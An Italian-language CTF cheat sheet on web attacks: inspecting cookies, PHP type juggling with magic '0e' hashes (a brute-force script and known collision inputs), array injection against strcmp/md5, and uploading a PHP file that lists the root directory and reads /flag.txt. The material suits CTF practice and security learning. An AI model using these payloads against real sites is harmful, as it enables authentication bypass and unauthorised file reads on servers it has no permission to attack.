#### Web
###### Cookies
puoi prendere e gestire i cookies in inspect poi sfruttare cyberchef magari per vedere cosa si nasconde la dietro
i cookies si trovano dentro storage

###### PHP Type Juggling
- **Confronto debole (`==`):** a differenza di `===` (che verifica tipo e valore), l'operatore `==` esegue una conversione implicita (_type juggling_) prima di confrontare due operandi.
- **Notazione scientifica su stringhe (`0e...`):** quando due stringhe iniziano con `0e` seguito esclusivamente da cifre decimali (`0-9`), PHP le interpreta entrambe come numeri in notazione scientifica ($0 \times 10^n = 0$), valutando `0 == 0` come `true` anche se le stringhe sono diverse.
```python
import hashlib

i = 0
while True:
    cand = f"0e{i}".encode()
    h = hashlib.md5(cand).hexdigest()[:24]  # adatta lo slice alla lunghezza richiesta
    if h.startswith("0e") and h[2:].isdigit():
        print(f"Payload: {cand.decode()} -> Hash: {h}")
        break
    i += 1
```
**Varianti frequenti:**
- **Due parametri diversi (`md5($a) == md5($b)`):** non serve bruteforce; bastano due input noti con hash `0e<30_cifre>` (es. `QNKCDZO` e `240610708` per MD5, oppure `aaroZmOk` e `aaK1STfY` per SHA1).
- **Array injection su `strcmp()` / `md5()`:** passando `?param[]=1` via query string o JSON, `md5($_GET['param'])` restituisce `NULL` (con warning), e in PHP `NULL == false` o `strcmp(array(), "secret") == 0` risulta vero su versioni PHP precedenti alla 8.0.

###### PHP FILE UPLOADING INJECTION
- **Testa l'upload base:** carica un'immagine legittima (`.jpg` o `.png`) e guarda nella risposta HTTP (o ispezionando la pagina) **il percorso esatto** in cui viene salvata (es. `/uploads/nomefile.jpg`).
- **Sonda i controlli lato client vs lato server:** prova a caricare un semplice file `test.php` con dentro `<?php phpinfo(); ?>` intercettando la richiesta con **Burp Suite** (così aggiri eventuali controlli JavaScript nel browser).
poi è possibile leggere file così 

```php
<?php
var_dump(scandir('/'));
echo file_get_contents('/flag.txt');
?>
```
